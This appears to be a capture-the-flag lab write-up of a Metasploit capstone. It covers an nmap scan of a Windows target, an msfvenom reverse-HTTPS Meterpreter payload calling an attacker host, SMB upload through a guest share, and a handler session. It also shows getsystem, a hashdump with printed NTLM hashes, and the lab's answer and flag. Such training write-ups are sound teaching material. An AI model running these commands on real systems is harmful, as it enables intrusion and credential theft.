# Metasploit Capstone

## Brief

Your team has uncovered a guest-writable share on the target Windows machine. There is a scheduled task that will run and delete any executable files uploaded to this share. The team also uncovered that the target only allows outbound HTTP/S traffic.

Your objectives:

1. Generate a Windows Meterpreter payload in EXE format using `msfvenom`.
2. Transfer the payload to the target machine.
3. Set up a handler in `msfconsole` and catch the Meterpreter session.
4. Use post-exploitation to dump password hashes of other users on the system.
5. Retrieve the flag.

---

## Initial NMap

```
nmap -A -T4 TARGETIP
```

## NMap Result

```
root@ip-10-129-104-231:~# nmap -A -T4 10.129.177.148
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-21 18:37 UTC
Stats: 0:00:29 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 99.82% done; ETC: 18:37 (0:00:00 remaining)
Nmap scan report for ip-10-129-177-148.eu-west-3.compute.internal (10.129.177.148)
Host is up (0.00069s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-21T18:38:06+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=capstone
| Not valid before: 2026-12-20T18:22:43
|_Not valid after:  2027-06-21T18:22:43
| rdp-ntlm-info: 
|   Target_Name: CAPSTONE
|   NetBIOS_Domain_Name: CAPSTONE
|   NetBIOS_Computer_Name: CAPSTONE
|   DNS_Domain_Name: capstone
|   DNS_Computer_Name: capstone
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-21T18:37:26+00:00
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (95%)
OS CPE: cpe:/o:microsoft:windows_10
Aggressive OS guesses: Microsoft Windows Server 2019 (95%), Microsoft Windows 10 1909 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-21T18:37:29
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

TRACEROUTE (using port 445/tcp)
HOP RTT     ADDRESS
1   0.78 ms ip-10-129-177-148.eu-west-3.compute.internal (10.129.177.148)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 55.66 seconds

```

## SMB Options

```
Module options (auxiliary/admin/smb/upload_file):

   Name         Current Setting  Required  Description
   ----         ---------------  --------  -----------
   FILE_LPATHS                   no        A file containing a list of local files to utilize
   FILE_RPATHS                   no        A file containing a list remote files relative to the share to operate on
   LPATH        /root/shell.exe  no        The path of the local file to utilize
   RPATH        shell.exe        no        The name of the remote file relative to the share to operate on
   SMBSHARE     public           yes       The name of a writeable share on the server


   Used when connecting via an existing SESSION:

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   no        The session to run this module on


   Used when making a new connection via RHOSTS:

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   RHOSTS     10.129.177.148   no        The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.htm
                                         l
   RPORT      445              no        The target port (TCP)
   SMBDomain  .                no        The Windows domain to use for authentication
   SMBPass                     no        The password for the specified username
   SMBUser    guest            no        The username to authenticate as
   THREADS    1                yes       The number of concurrent threads (max one per host)


View the full module info with the info, or info -d command.

```

---

# Planned Attack Path

## Generating the Payload

This generates the payload file to be dumped on the target of evaluation.

```bash
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=ATTACKERIP LPORT=443 -f exe -o shell.exe
```

Output:

```shell
root@ip-10-128-88-90:~# msfvenom -p windows/x64/meterpreter_reverse_https LHOST=10.128.88.90 LPORT=4444 -f exe -o shell.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 262574 bytes
Final size of exe file: 269824 bytes
Saved as: shell.exe

```

## Starting the Handler

This sets a handle to listen for the meterpreter session.

```bash
msfconsole
use multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_https
set LHOST ATTACKERIP
set LPORT 443
set exitonsession false
```

## Uploading the Payload

This is done in a new terminal session to upload the payload to the target of evaluation.

```bash
use auxiliary/admin/smb/upload_file
set rhosts TARGETIP
set smbuser guest
set smbshare public
set lpath /root/shell.exe
set rpath shell.exe
```

## Post Exploitation Activity

Initial commands to understand placement within the target of evaluation.

```bash
# To determine more information about target of evaluation
sysinfo

# To establish id
getuid

# To get back to system
getsystem

# Process
pid
ps
```

To get credentials for activity:

```bash
# To get credentials
hashdump
```

---

# Shell Commands

```bash
meterpreter > sysinfo
Computer        : CAPSTONE
OS              : Windows Server 2019 (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 0
Meterpreter     : x6
```

```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

Extracting Hashes

```bash
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2dfe3378335d43f9764e581b856a662a:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
jim:1008:aad3b435b51404eeaad3b435b51404ee:1e3fe826df1e5af582a98c034cafa9f4:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:58f8e0214224aebc2c5f82fb7cb47ca1:::
```

Answer for the question: 1e3fe826df1e5af582a98c034cafa9f4

Finding the flag

```
meterpreter > search -d 'C:\Users\Administrator' -f flag*
Found 1 result...
=================

Path                                       Size (bytes)  Modified (UTC)
----                                       ------------  --------------
C:\Users\Administrator\Documents\flag.txt  39            2026-04-24 12:24:48 +0000

meterpreter > cat 'C:\Users\Administrator\Documents\flag.txt'
THM{capst0ne_pwn3d_v1a_writable_share}
```
